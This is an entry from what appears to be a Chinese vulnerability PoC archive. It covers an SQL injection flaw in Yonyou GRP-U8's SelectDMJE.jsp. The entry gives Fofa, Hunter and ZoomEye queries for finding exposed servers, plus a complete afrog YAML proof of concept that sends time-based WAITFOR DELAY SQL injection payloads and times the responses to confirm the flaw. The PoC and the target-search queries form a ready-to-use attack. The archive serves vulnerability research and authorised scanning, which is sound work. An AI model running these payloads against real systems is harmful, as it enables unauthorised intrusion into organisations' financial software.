---
title: 'yonyou-grp-u8-selectdmje-jsp-sqli: 用友GRP-U8 selectdmje.jsp 存在sql注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友GRP-U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-selectdmje-jsp-sqli.yaml
biupoc_url: https://poc.biu.life/ti/SYoxyd-EIzzz2a3qYzLde9GIbnGd5OoFXoYlYXTZBTsUe132Nx7o1t8TZLBx0ZADbaWYZnHy9ifTwTKlF4K_-AhFhoUyQ9XHFHmR7BLn-ryIKfX4atnyclo-dpyeFBcBbYm7Qg
references:
- https://blog.csdn.net/qq_39573664/article/details/135770530
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-SelectDMJE.jsp_SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3910436.html
- https://www.secrss.com/articles/59147
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-58024
---

# yonyou-grp-u8-selectdmje-jsp-sqli: 用友GRP-U8 selectdmje.jsp 存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/SYoxyd-EIzzz2a3qYzLde9GIbnGd5OoFXoYlYXTZBTsUe132Nx7o1t8TZLBx0ZADbaWYZnHy9ifTwTKlF4K_-AhFhoUyQ9XHFHmR7BLn-ryIKfX4atnyclo-dpyeFBcBbYm7Qg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友GRP-U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

在用友GRP-U8的SelectDMJE.jsp gsdm参数存在SQL注入漏洞，由于用友GRP-U8未对用户的输入进行有效的过滤，直接将其拼接进了SQL查询语句中，导致系统出现SQL注入漏洞。Fofa: app="用友-GRP-U8"Hunter: app.name="用友GRP-U8 OA"ZoomEye: app:"用友GRP-U8"

## PoC

```yaml
id: yonyou-grp-u8-selectdmje-jsp-sqli

info:
  name: 用友GRP-U8 selectdmje.jsp 存在sql注入漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |
    在用友GRP-U8的SelectDMJE.jsp gsdm参数存在SQL注入漏洞，由于用友GRP-U8未对用户的输入进行有效的过滤，直接将其拼接进了SQL查询语句中，导致系统出现SQL注入漏洞。 
    Fofa: app="用友-GRP-U8"
    Hunter: app.name="用友GRP-U8 OA"
    ZoomEye: app:"用友GRP-U8"
  reference:
    - https://mp.weixin.qq.com/s/FxOx3jo-WGBDLNmT1lcRuA
  tags: yonyou,u8,sqli
  created: 2023/12/10

rules:
  r0:
    request:
      method: GET
      path: /u8qx/SelectDMJE.jsp?kjnd=1';WAITFOR DELAY '0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: /u8qx/SelectDMJE.jsp?kjnd=1';WAITFOR DELAY '0:0:6'--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: GET
      path: /u8qx/SelectDMJE.jsp?kjnd=1';WAITFOR DELAY '0:0:10'--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: GET
      path: /u8qx/SelectDMJE.jsp?kjnd=1';WAITFOR DELAY '0:0:6'--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-selectdmje-jsp-sqli-用友grp-u8-selectdmje-jsp-存在sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-grp-u8-selectdmje-jsp-sqli-用友grp-u8-selectdmje-jsp-存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-selectdmje-jsp-sqli.yaml
- https://blog.csdn.net/qq_39573664/article/details/135770530
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BGRP-U8-SelectDMJE.jsp_SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3910436.html
- https://www.secrss.com/articles/59147
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-58024
